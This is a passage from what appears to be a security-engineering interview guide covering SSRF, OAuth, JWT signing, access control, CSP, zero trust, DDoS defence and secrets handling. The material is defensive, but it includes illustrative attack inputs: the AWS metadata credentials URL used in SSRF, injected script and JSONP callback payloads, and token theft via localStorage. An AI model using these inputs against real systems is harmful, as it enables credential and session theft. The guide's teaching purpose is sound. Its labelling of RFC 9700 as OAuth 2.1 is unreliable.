In the 2019 Capital One breach, a WAF (Web Application Firewall) running on an AWS EC2 instance had an SSRF vulnerability, likely in a feature that fetched external URLs for preview or validation. The attacker sent a request causing the WAF to fetch `http://169.254.169.254/latest/meta-data/iam/security-credentials/` - the AWS Instance Metadata Service endpoint. This endpoint returns the temporary IAM credentials associated with the EC2 instance's attached IAM role. The WAF's IAM role had been granted S3 permissions far broader than necessary. Using the temporary credentials, the attacker enumerated and downloaded over 100 million customer records across multiple S3 buckets.

Defenses: strict URL allowlisting (only permit fetching from known legitimate hosts); block all private IP ranges and link-local ranges (10.x, 172.16.x, 192.168.x, 169.254.x) at the application level; use AWS IMDSv2 which requires a two-step protocol (PUT to get a session token, then GET with that token) that SSRF attacks typically cannot complete; apply least-privilege IAM policies so the EC2 role has only the minimum permissions required.

### Q15: How does OAuth 2.0 handle token revocation and what edge cases exist?

RFC 7009 defines the token revocation endpoint: the client POSTs the token to `/revoke`. The authorization server marks it invalid in its storage. Straightforward in concept, complex in distributed implementation.

Edge cases: Resource servers that cache token introspection results will not immediately know about revocation. If a resource server caches "this token is valid" for 5 minutes, a revoked token remains usable during that window. Short cache TTLs or push-based invalidation (webhook to resource servers) address this. Refresh token families and rotation: when a refresh token is rotated (used to obtain a new refresh token), the old one should be invalidated. But what if the old refresh token is used again? This indicates potential token theft - the correct response is to revoke the entire token family (all tokens issued from the same initial grant). Cascade revocation: revoking a refresh token should cascade to revoke all access tokens derived from it, but implementations vary. Some only invalidate future access token issuance without affecting already-issued access tokens. Cross-device implications: in multi-device scenarios, a refresh token per device means revoking one device's token should not affect others. Token issuance must be scoped per device with separate refresh token families.

### Q16: What is the difference between symmetric and asymmetric JWT signing?

Symmetric signing (HS256, HS384, HS512) uses a single secret key for both signing and verification. Every party that needs to verify JWTs must possess this secret. In a microservices architecture with 20 services all needing to validate user JWTs, all 20 must have the secret. A breach of any single service compromises the signing capability. Anyone with the secret can forge tokens. Simple to implement and computationally fast.

Asymmetric signing (RS256, RS384, RS512, ES256, ES384, ES512) uses a private key for signing and a corresponding public key for verification. The private key never leaves the authentication service. The public key can be distributed freely (it is, after all, public). Services verify tokens using the public key without any security concern about distributing it. A compromise of a resource server does not enable token forgery because the resource server only has the public key.

ES256 (ECDSA with P-256 curve) is preferred over RS256 (RSA-PKCS1.5 with 2048-bit key) for new implementations: ES256 signatures are 64 bytes vs RS256's 256 bytes, key generation and verification are faster, and ECDSA is considered more future-resistant. For RS256, minimum 2048-bit keys (4096 recommended for long-lived applications).

Key rotation: serve multiple public keys at `/.well-known/jwks.json`, each identified by `kid` (Key ID). New tokens reference the new `kid`. Old tokens still verify against the old key while they remain valid. Once all old tokens expire, retire the old key from the JWKS endpoint.

### Q17: Explain RBAC vs ABAC and when to choose each.

RBAC (Role-Based Access Control) assigns permissions to roles and assigns roles to users. Access decisions are: "Does this user have a role that permits this action?" Fast to evaluate (check a set membership). Easy to audit ("who has admin role? list all admin-role users"). Maps cleanly to organizational structures (engineer, manager, admin, billing-admin). Fails when permission requirements are complex combinations of context: department X can access records from department X only during business hours if the record classification matches the user's clearance level - this requires many roles to represent all valid combinations, leading to "role explosion."

ABAC (Attribute-Based Access Control) evaluates policies based on attributes: user attributes (department, clearance, location), resource attributes (classification, owner, creation date), environment attributes (time of day, network location), and requested action. Extremely expressive: complex regulatory requirements can be encoded directly. Expensive to evaluate (policy evaluation for every request). Hard to audit ("who can access document X?" requires evaluating every user against the policy for document X). Difficult to debug permission denials.

In practice, most production systems layer both: RBAC for coarse-grained access control (you must have `editor` role to call the edit endpoint at all), ABAC or ReBAC for fine-grained resource-level decisions (can this specific editor modify this specific document, given their department and the document's owner?). Google's Zanzibar paper describes the ReBAC model used for Google's authorization at scale: representing permissions as relationships in a graph ("user Alice is editor of document D") enables efficient evaluation of resource-level permissions without policy rule evaluation overhead.

### Q18: How would you design a rate limiter resilient to Redis failures?

The first question is: what is the rate limiter protecting? For security (brute force prevention on login), availability takes a back seat to security - fail closed (reject all requests when Redis is unavailable) is acceptable. For API quotas and fair use enforcement, availability matters more - fail open (allow requests when Redis is unavailable) may be acceptable.

Implementation for resilience: use Redis Sentinel or Redis Cluster for high availability, reducing the failure probability. For remaining failure windows, implement a circuit breaker: detect Redis unavailability (consecutive connection failures or error rate), open the circuit, activate fallback behavior, attempt to recover. Fallback options: in-memory rate limiting per application instance (not globally accurate, but prevents unbounded abuse), approximate counting using a simpler data structure, or allow-with-logging (log all requests during Redis outage for post-hoc analysis).

Operational atomic operations: use Lua scripts in Redis for atomic `INCR + EXPIRE` operations to prevent race conditions where two concurrent requests both read zero and both conclude they are under the limit. Redis transactions (MULTI/EXEC) work for single-node but not in cluster mode. Lua scripts execute atomically on a single Redis node and work in both configurations.

For the security case (rate limiting login attempts), the correct answer is: fail closed with a very short timeout on Redis operations (20ms). If Redis does not respond within 20ms, return 429 and log the incident. An attacker cannot exploit Redis outages to bypass brute force protection.

### Q19: JWT in localStorage vs httpOnly cookie - which is more secure and why?

localStorage is accessible to any JavaScript executing on the page. XSS vulnerability of any severity - a reflected XSS in a search parameter, a stored XSS in a user comment, a DOM-based XSS in a URL fragment - allows attacker-controlled JavaScript to read the JWT via `localStorage.getItem('token')` and exfiltrate it. The stolen token works from anywhere, indefinitely until expiry. The token is fully portable, equivalent to stealing a physical key.

httpOnly cookies cannot be read by JavaScript. The `HttpOnly` flag instructs the browser to never expose the cookie value to JavaScript, regardless of document.cookie calls. Even if an attacker injects arbitrary JavaScript via XSS, they cannot read the token value. They CAN make authenticated requests that include the cookie (the browser automatically attaches it), but the token cannot be stolen and used from external infrastructure. The attack surface is limited to the user's browser session during active exploitation. httpOnly cookies require CSRF protection since cross-site requests automatically include cookies.

The recommended architecture for SPAs: Backend-for-Frontend (BFF) pattern. A thin BFF server (same domain as the SPA) handles the OAuth2/OIDC flow, receives tokens, and stores them in httpOnly cookies. The SPA communicates only with the BFF, never directly holding tokens. The BFF proxies API calls, attaching the appropriate bearer token from its cookie. JavaScript in the SPA never sees a token. This provides the best security properties at the cost of an additional service.

### Q20: How does Content Security Policy prevent XSS and what are its key limitations?

CSP is a browser security mechanism defined via HTTP response header that specifies which content sources are trusted. `Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'` tells the browser: default to same-origin resources only; for scripts, only execute same-origin scripts that also have a `nonce` attribute matching the provided nonce value.

The nonce is the key mechanism. The server generates a cryptographically random value per response (minimum 128 bits, typically 256 bits), embeds it in the CSP header, and embeds it in legitimate script tags: `<script nonce="abc123">legit code</script>`. If an attacker injects `<script>evil()</script>` via XSS, the injected script lacks the nonce. The browser checks: does this script have the nonce from the CSP header? No. Block execution. XSS attack neutralized even if injection succeeded.

Limitations: nonces must be generated fresh per response (static nonces defeat the purpose - an attacker can reuse them). `unsafe-inline` mode (sometimes needed for legacy code) removes nonce requirements and negates XSS protection. `unsafe-eval` (required by some older frameworks) allows `eval()` and `new Function()` which are XSS vectors. Trusted-types violations: without Trusted Types enforcement, `innerHTML` assignments remain dangerous. JSONP endpoints on allowlisted domains are abusable: `<script src="trusted-cdn.com/jsonp?callback=evil()">` executes because trusted-cdn.com is allowlisted, even though the callback parameter is attacker-controlled. Content injection through iframe (CSP on parent does not protect against malicious iframes unless frame-src is restricted). Despite these limitations, CSP with nonces and `strict-dynamic` represents the state of the art for XSS mitigation in production web applications.

### Q21: What unsolved problems remain in distributed systems security that staff/principal engineers should know?

Post-quantum cryptography migration is the most time-critical. NIST finalized ML-KEM (Kyber), ML-DSA (Dilithium), and SLH-DSA (SPHINCS+) as post-quantum standards in 2024. RSA-2048 and P-256 ECDSA, which underpin TLS certificates, JWTs, code signing, and PKI, are theoretically vulnerable to Shor's algorithm on a sufficiently powerful quantum computer. "Harvest now, decrypt later" attacks (recording encrypted traffic today for decryption when quantum computing matures) mean that data with long confidentiality requirements (state secrets, medical records) is at risk from current traffic capture. The migration challenge: updating every system that touches cryptography while maintaining backward compatibility, across thousands of libraries and applications, over a decade-long timeline.

Software supply chain security remains largely unsolved at scale. The SLSA (Supply chain Levels for Software Artifacts) framework provides a structured approach to securing build pipelines and artifact provenance, but attaining even Level 3 requires significant infrastructure changes. Transitive dependency verification (verifying that the library your library uses was built reproducibly from its source) is an open research problem. The npm ecosystem alone has millions of packages with complex transitive dependency graphs.

Formal verification of security properties for production systems remains intractable. We can prove properties of specific cryptographic algorithms and small programs, but proving that an entire distributed system is free from security vulnerabilities at the system level (where emergent behaviors arise from service interactions, timing, and state) is not practically achievable. Production systems rely on testing, monitoring, and defense in depth rather than mathematical security guarantees.

---

## Top 10 Interview Questions

### Q1: Walk me through how you would design the authentication and authorization system for a large-scale SaaS platform with millions of users.

I would design this in clearly separated layers with explicit responsibility boundaries.

**Authentication Layer**: Users authenticate via username/password or OAuth2 social login (Google, GitHub). Passwords are stored using Argon2id (time_cost=3, memory_cost=65536 KB, parallelism=4). On successful authentication, the system issues a short-lived access token (JWT signed with RS256, 15-minute expiry, containing user ID, org ID, role, and jti for optional revocation) and a long-lived refresh token (cryptographically random opaque string, 30-day expiry, stored as a SHA-256 hash in the database with a `used` flag for rotation detection).

The Auth Service is a dedicated microservice, separate from the main application. It owns the signing key pair and all credential validation logic. The JWKS endpoint exposes the public key, allowing all other services to independently verify access tokens without contacting the Auth Service on each request. This enables horizontal scaling without a centralized validation bottleneck.

For web clients: tokens in httpOnly, Secure, SameSite=Strict cookies. For mobile and API clients: access tokens in memory or secure device storage (iOS Keychain, Android Keystore). A Backend-for-Frontend service handles the web SPA case.

**Authorization Layer**: RBAC for coarse-grained access control - each user has a role within each organization (owner, admin, member, viewer). The JWT contains the user's org_id and role. Route-level middleware enforces minimum required role. For fine-grained resource authorization (can user A modify document B?), a ReBAC policy service evaluates relationship-based permissions. This scales better than ABAC evaluation and avoids role explosion.

Multi-tenant isolation: middleware verifies on every request that the resource's organization ID matches the authenticated user's organization ID. This is not scattered through business logic but enforced centrally.

**Hardening**: MFA via TOTP mandatory for admin roles, optional for members. Rate limiting: 5 failed logins per account per 15 minutes triggers account lockout; 20 per IP per hour triggers IP block. Suspicious login detection (new geography, new device fingerprint) triggers step-up authentication email. All auth events written to immutable audit storage (S3 with Object Lock, CloudTrail).

**Revocation**: Refresh token rotation with theft detection - if an already-used refresh token is presented, revoke all tokens for that user immediately. Access tokens use short TTL plus a Redis blocklist (keyed by jti) for emergency revocation in compromise scenarios.

---

### Q2: Explain the OAuth 2.0 Authorization Code flow with PKCE and why it is necessary for single-page applications.

OAuth 2.0 Authorization Code flow without PKCE requires a `client_secret` to exchange the authorization code for tokens. The secret authenticates the legitimate client during the token exchange. Server-side web applications can hold this secret securely in server memory, never exposing it to the browser. SPAs have no equivalent secure storage - the JavaScript bundle is visible to all users, the secret would be exposed in browser dev tools, and any XSS vulnerability could extract it.

PKCE (Proof Key for Code Exchange, RFC 7636) solves this with a per-request cryptographic challenge that replaces the static secret. Before initiating the authorization flow, the SPA generates a `code_verifier`: a cryptographically random string of 43-128 characters drawn from [A-Z][a-z][0-9]-._~ (providing approximately 256+ bits of entropy with `secrets.token_urlsafe(96)` in Python). The SPA computes `code_challenge = BASE64URL(SHA256(code_verifier))` and sends the challenge in the authorization request along with `code_challenge_method=S256`. The authorization server stores this challenge bound to the issued code.

During token exchange, the SPA sends the original `code_verifier`. The authorization server recomputes `SHA256(code_verifier)` and verifies it matches the stored challenge. A man-in-the-middle who intercepts the authorization code redirect cannot exchange it because they do not know the `code_verifier`, which was generated in-memory on the legitimate SPA instance and never transmitted until this exchange step.

The `state` parameter must be validated to prevent CSRF on the OAuth callback - store it in sessionStorage before redirecting, verify it matches on return. OIDC adds `nonce` to prevent ID token replay attacks. Per RFC 9700 (OAuth 2.1), PKCE is mandatory for all public clients and recommended for confidential clients. The implicit flow (tokens in URL fragment) is deprecated because tokens in URLs appear in browser history, server logs, and referrer headers.

---

### Q3: How would you prevent SQL injection in a legacy codebase with millions of lines using string concatenation?

This is a realistic enterprise problem requiring layered response, not a single fix.

**Immediate triage (day 1-3)**: Treat it as an active incident. Deploy a WAF with OWASP Core Rule Set covering SQL injection patterns - this provides immediate protection without code changes. AWS WAF, Cloudflare WAF, and ModSecurity with CRS are standard options. WAFs can be bypassed with obfuscated payloads but raise the bar significantly. Simultaneously, audit and restrict database user permissions: the application account should have only SELECT, INSERT, UPDATE on specific tables. Removing DROP, CREATE, ALTER, TRUNCATE, and stored procedure execution limits the damage if injection succeeds. Enable database query logging and create alerts for anomalous patterns.

**Systematic remediation (weeks 1-12)**: Use automated DAST tools (OWASP ZAP, sqlmap in audit mode) against staging to enumerate vulnerable endpoints rather than relying on manual code review at scale. Prioritize highest-risk endpoints: login, search, anything mapping user input to database IDs. Implement parameterized queries for these first. Establish a code review gate blocking merges that contain SQL string concatenation patterns. Add SAST rules (Semgrep, SonarQube) to enforce this in CI. Measure: percentage of SQL queries using parameterized form, tracked weekly.

**Long-term architecture**: Migrate to an ORM where parameterized queries are the default and raw SQL requires explicit opt-in. For stored procedures, audit each for dynamic SQL construction via `EXEC(@sql)` patterns. For reporting and complex queries that resist ORM abstraction, establish a library of validated query templates with parameterization enforced by code review.

Do not overlook second-order injection: data safely stored via parameterized queries that is later used in string-concatenated queries in batch jobs, admin tools, or ETL scripts. The vulnerable code path may not be in user-facing code. Audit all code that reads from the database and constructs subsequent queries.

---

### Q4: Design a system to detect and prevent credential stuffing attacks at scale.

Credential stuffing uses leaked username/password pairs from other services' breaches. Users who reuse passwords across services are vulnerable. At scale, you need both detection and prevention working in concert.

**Signal collection**: Track login outcomes per (IP, time_window), per (username, time_window), per (fingerprint, time_window), and globally across the service. Normal baseline: approximately 2-5% failure rate. Stuffing attacks often show 70-90% failure rates globally or per attacker session. Velocity anomalies: a single username receiving 500 attempts in 1 minute is clearly attack, not user fat-fingering. Distributed stuffing: each IP may send only 1-2 attempts per hour, individually under any threshold, but hundreds of IPs coordinating shows in global failure rate and per-username velocity.

**Defense layers**: Progressive friction based on risk signals - assign a risk score per attempt (0-100) based on IP reputation, velocity, device fingerprint newness, geographic anomaly, time-of-day. Low risk: normal flow. Medium risk: CAPTCHA or email verification. High risk: block. This is low-friction for legitimate users and high-cost for automated attacks.

Breached credential check: integrate with HaveIBeenPwned's k-anonymity API at login time. Hash the password with SHA-1, send the first 5 hex characters, receive matching hashes. If the credential appears in a known breach, force password reset regardless of login success. This breaks stuffing attacks using old leaked databases.

Device and behavioral fingerprinting: canvas API, WebGL renderer, font enumeration, timing characteristics. Automated tools generate statistically distinct fingerprints from human users. New fingerprints with high failure rates indicate automation.

MFA is the ultimate defense: even a successful credential stuffing attempt fails if the second factor is not in the leaked database. Enforce MFA for accounts with elevated privileges, payment information, or sensitive data access.

Alert users on successful login from new devices/locations via email with "Secure your account" link. This converts successful attacks into detectable incidents.

---

### Q5: Explain zero trust networking in microservices and describe a complete implementation.

Zero trust eliminates the assumption that traffic within a network perimeter is trustworthy. The premise: assume an attacker is already inside. Every service-to-service call must be authenticated and authorized independently.

The problem in microservices: with 50 services all reachable from each other on internal network, compromising one service (via XSS in its admin UI, a vulnerable library, or insider threat) gives an attacker free lateral movement. They can call the payment service, the user service, the database - anything network-reachable from the compromised service. This is exactly how most enterprise breaches escalate from initial foothold to catastrophic impact.

**Layer 1 - Service Identity via SPIFFE/SPIRE**: Every Kubernetes pod receives a cryptographic identity through SPIRE (SPIFFE Runtime Environment). SPIRE's server attests the node's identity via the Kubernetes API, then attests each pod via service account token verification. Each pod receives an X.509 SVID (SPIFFE Verifiable Identity Document) containing a SPIFFE URI: `spiffe://production.company.com/ns/payments/sa/payment-service`. This certificate has a 1-hour TTL and is automatically rotated by the SPIRE agent without application involvement.

**Layer 2 - Mutual TLS via Istio**: Istio's sidecar (Envoy) intercepts all inbound and outbound traffic. With PeerAuthentication set to STRICT mode, all service-to-service traffic uses mTLS. The application code connects to localhost; Envoy handles TLS termination and origination transparently. Services cannot communicate without mutual certificate verification.

**Layer 3 - Fine-grained Authorization**: Istio AuthorizationPolicy defines which authenticated services can call which endpoints. The payment service policy allows only order-service to call POST /api/payment/*, only at the allowed rate. All other callers receive 403 regardless of their valid certificate. Default deny: any endpoint without an explicit AuthorizationPolicy allowing access is inaccessible.

**Layer 4 - Egress control**: Services should only reach external hosts on an allowlist. Istio ServiceEntry and EgressGateway enforce this. A compromised service cannot establish outbound connections to attacker-controlled infrastructure.

**Layer 5 - Monitoring**: Istio's automatic telemetry (metrics, distributed traces, access logs) records every service call including source SPIFFE identity, destination, HTTP method, path, status code, and latency. SIEM rules detect unusual communication patterns: a service calling another it has never called before, or at unusual volumes, indicates potential compromise.

---

### Q6: What are the most critical security headers for a web application and why does each matter?

Security headers are HTTP response headers that instruct browsers to enforce specific security behaviors. They represent high-ROI security controls - a few configuration lines prevent entire attack categories.

**Content-Security-Policy** is the most powerful and complex. A strict nonce-based policy (`default-src 'self'; script-src 'self' 'nonce-RANDOM'; object-src 'none'; base-uri 'self'`) prevents XSS-injected scripts from executing even when injection succeeds. The nonce is a cryptographically random value generated per response by the server, embedded in the CSP header and in each legitimate script tag. Browser verifies the nonce matches before executing any script. Attacker-injected scripts lack the nonce and are blocked. Implementation requires eliminating all inline event handlers and inline scripts without nonces, which may require refactoring legacy code. The investment is significant but the XSS mitigation is comprehensive.

**Strict-Transport-Security** with `max-age=31536000; includeSubDomains; preload` enforces HTTPS-only access for one year across all subdomains. HSTS preloading ensures the browser enforces HTTPS even on first visit, before any HTTP request is made. This eliminates SSL stripping attacks entirely. Once preloaded, the domain cannot be accessed via HTTP even if the site's HTTPS is unavailable.

**X-Frame-Options: DENY** prevents the page from being embedded in iframes on other origins. Without this, an attacker can embed your page in an invisible iframe, overlay deceptive UI, and trick users into clicking buttons on your page (clicking approve a transaction, change a setting) while believing they are clicking the attacker's UI. The CSP `frame-ancestors 'none'` directive is the modern equivalent with more flexibility.

**X-Content-Type-Options: nosniff** prevents browsers from inferring content types by inspecting content. Without it, a browser might execute a file whose Content-Type is image/png if the byte pattern matches JavaScript. This bypasses upload-based content filtering.

**Referrer-Policy: strict-origin-when-cross-origin** prevents full URLs from leaking in Referer headers during cross-origin navigation. URLs sometimes contain session identifiers, user IDs, search terms, or other sensitive information that should not be sent to third-party analytics embedded in pages.

---

### Q7: Describe the complete lifecycle of an API key from generation to revocation.

**Generation**: Use a cryptographically secure random number generator providing minimum 256 bits of entropy. Python's `secrets.token_urlsafe(32)` generates 256 bits of entropy encoded as URL-safe base64. Never use `random`, `Math.random()`, UUID (only 122 random bits), or timestamp-based generation. Add a structured prefix identifying key type and environment: `sk_live_` for production secret keys, `pk_test_` for test publishable keys. Prefixes enable pattern-based secret detection via regex in source code scanning tools. Show the plaintext key exactly once - if the user loses it, they create a new one.

**Storage**: Hash the key with SHA-256 before storing. For long random tokens (unlike passwords), SHA-256 is appropriate because the input entropy (256 bits) prevents rainbow table attacks. Store alongside: SHA-256 hash (indexed, used for lookup), human-readable name, creation timestamp, creator user ID, last-used timestamp, last-used IP address, expiry date (nullable), active status boolean, and permission scopes.

**Validation on each request**: Extract key from Authorization header, compute SHA-256, query by hash (indexed). Check: record exists, is active, not expired. Return the associated metadata (user ID, org ID, scopes) for downstream authorization. Update last-used timestamp and IP asynchronously (write to a queue rather than blocking the request). Total time: under 2ms with proper indexing.

**Scoping**: Each key has explicit permission scopes. A read-only analytics key cannot write data. A webhook delivery key cannot access user credentials. Scope checking is separate from authentication (knowing you have the key) - it is authorization (knowing what the key permits).

**Rotation**: Keys should support configurable expiry. Provide "rotation mode" where a new key is issued while the old one remains valid for a configurable transition period (24-72 hours). Send expiry notifications at 30 days, 7 days, 1 day before expiration. Provide API for programmatic rotation to enable automation.

**Leak detection and response**: Monitor public repositories (GitHub, GitLab, npm, PyPI), paste sites, and security disclosure channels for your key prefix patterns. Commercial services (GitGuardian, Trufflesecurity) do this at scale. On detection: revoke immediately, notify the key owner, audit all access using that key for the preceding 30 days, determine scope of potential data exposure for breach notification analysis.

---

### Q8: What is the OWASP Top 10 and how would you systematically address these risks in a new application?

The OWASP Top 10 represents the most critical web application security risks, derived from vulnerability data across thousands of real applications. Each category encompasses multiple specific vulnerability types. For a new application, I would address them systematically across the development lifecycle.

**Design phase**: Threat model the application before writing code. STRIDE analysis (Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege) on each data flow identifies A4 (Insecure Design) issues before they become vulnerabilities. Document trust boundaries, data classifications, and required security controls. This is where you decide whether you need end-to-end encryption, audit trails, MFA requirements - not after the system is built.

**Development phase with security built-in**: For A1 (Broken Access Control): design middleware that denies all access by default; explicit grants required; centralized enforcement not scattered through business logic; test IDOR scenarios for every data type. For A3 (Injection): zero tolerance for string-concatenated queries; ORM as default; parameterized raw SQL only with explicit review. For A2 (Cryptographic Failures): encrypt sensitive fields at rest (AES-256-GCM); TLS 1.3 minimum; Argon2id for passwords; no MD5/SHA-1 for security purposes. For A7 (Authentication Failures): session regeneration post-login; account lockout; refresh token rotation; MFA support from day one.

**CI/CD phase - automated scanning in the pipeline**: SAST (Semgrep, SonarQube, CodeQL) on every pull request - catch injection patterns, hardcoded credentials, insecure randomness in code. SCA (Snyk, OWASP Dependency-Check) on every build - block deployments with critical CVEs. Container scanning (Trivy) on every image build. Secret scanning (Gitleaks, GitHub Advanced Security) as pre-commit hook and CI stage. DAST (OWASP ZAP) against a deployed staging environment before production promotion - catches runtime vulnerabilities static analysis misses.

**Operations - monitoring for A9**: Centralized structured logging with queryable fields. Alert on: authentication failure rates above baseline (brute force indicator), authorization failures on sensitive endpoints, unusual data access volumes (bulk downloads), new admin account creation. Mean Time to Detect (MTTD) for security incidents is the key metric - organizations with strong logging detect breaches in hours; those without detect them in months or not at all.

---

### Q9: How does DDoS mitigation work at cloud scale? Walk through how you would architect a DDoS-resistant system.

DDoS mitigation requires different techniques for different attack types. A single approach leaves gaps. The architecture layers defenses from the network edge to the application.

**Volumetric attacks (L3/L4) - handled by anycast and provider capacity**: Attacks exceeding the origin's network connection capacity cannot be handled at the origin. The defense is capacity and distribution. CDNs and DDoS mitigation providers use BGP anycast: the same IP address is announced from 200+ geographic locations. Attack traffic naturally routes to the nearest point of presence where it is handled by that PoP's local capacity. Cloudflare's network has over 100 Tbps of aggregate capacity; most attacks are small by comparison. For attacks that approach CDN capacity limits, upstream providers null-route (BGP blackhole) the target IP range at the ISP level - traffic never reaches the CDN. This stops the attack but also blocks legitimate traffic, making it a last resort.

**Protocol attacks (L4) - SYN cookies at OS level**: SYN floods exploit TCP handshake state allocation. The Linux kernel's SYN cookie implementation eliminates this: instead of allocating a TCB (Transmission Control Block) for each SYN, the server encodes connection parameters in the TCP sequence number of the SYN-ACK. Memory is only allocated when a valid ACK is received, which requires the client to correctly acknowledge the encoded sequence number. Spoofed SYN packets generate no state.

**Application layer attacks (L7) - CDN edge intelligence**: HTTP floods, Slowloris, and CC attacks reach the CDN but appear as legitimate HTTP. Defense: behavioral bot detection analyzing JavaScript execution capability (bots often do not fully execute JS), mouse movement patterns, click timing statistics, browser fingerprint consistency, and request timing. Progressive challenge system: clean traffic flows freely; suspicious traffic receives a JavaScript challenge (requires 200ms CPU computation); highly suspicious receives CAPTCHA. IP reputation blocklists handle known malicious infrastructure.

**Origin protection - never expose origin IP**: All traffic must traverse the CDN. Configure origin to accept connections only from CDN IP ranges. Better: use Cloudflare Tunnel or AWS PrivateLink where the origin makes an outbound connection to the CDN - no inbound ports exposed on origin. If the origin IP is discovered (SSL certificate transparency, DNS history, email headers), attackers bypass the CDN. Periodic audits of what your origin IP is exposed to are essential.

**Application resilience during attack**: Even with CDN protection, elevated traffic may reach the origin. Circuit breakers shed non-critical load. Aggressive caching (CDN-level and application-level) reduces per-request origin cost. Auto-scaling with pre-warmed capacity handles traffic spikes without cold-start latency. Rate limiting at the application level provides a final backstop.

---

### Q10: You discover your company stores secrets in .env files committed to git. How do you fix this end-to-end?

This is simultaneously an active security incident requiring immediate response and a systemic process failure requiring permanent remediation.

**Incident response (days 1-3)**: Secrets committed to git must be treated as already compromised. Assume every person who has cloned the repository, every CI/CD system that has checked it out, and every service that has synced it has potentially seen these secrets. Scan the complete git history - not just the current HEAD - using trufflehog or gitleaks with `--all` flag. Every secret that has ever appeared in any commit is potentially exposed. Rotate each identified secret immediately. Accept temporary service disruption if necessary; a known-compromised secret is an active threat. Notify the security team and evaluate breach notification obligations if secrets controlled access to systems containing personal or regulated data.

**Immediate prevention (week 1)**: Install pre-commit hooks on all developer machines using detect-secrets or git-secrets. Configure the CI/CD pipeline to scan for secrets on every push (GitHub Advanced Security, GitGuardian, or Semgrep with secret detection rules). This prevents new secrets from entering the repository while the migration proceeds. Conduct mandatory training for all developers: what happened, why it is serious, what the new process is. Real examples from your own codebase are more effective than abstract explanations.

**Secret management infrastructure (months 1-3)**: Deploy an appropriate secrets management solution. For AWS environments: AWS Secrets Manager with IAM roles provides the lowest operational overhead, native rotation for RDS credentials, and CloudTrail audit logging. For multi-cloud or on-premise: HashiCorp Vault provides the richest feature set including dynamic secrets, fine-grained policies, and comprehensive audit logging. For Kubernetes: External Secrets Operator synchronizes from the central store into Kubernetes Secrets at runtime. Migrate services systematically: store the secret in the central store, update the application to fetch it programmatically at startup, remove from .env and git history, test in staging, deploy.

**Long-term governance**: Secret rotation policy: all secrets have a maximum lifetime (90 days for most, shorter for critical credentials). Automate rotation where supported. Quarterly access reviews: who and what has access to each secret; revoke stale access. Schedule recurring git history scans across all repositories. Track metrics: percentage of secrets with automated rotation, days since last rotation per secret, number requiring manual rotation exemptions.

**The culture fix**: The root cause is that committing to .env was easier than the secure alternative. Invert this friction balance: provide an internal library where `get_secret("db/password")` is one line and works identically in development and production. Make the secure path require less code than the insecure path. Simultaneously, add friction to insecure paths through pre-commit hooks, PR review checklists, and automated pipeline gates. When the secure approach is the path of least resistance, engineers default to it.

---

*Document version: 2024. Security evolves continuously. Validate current recommendations against OWASP, NIST SP 800-63b, and vendor security advisories.*
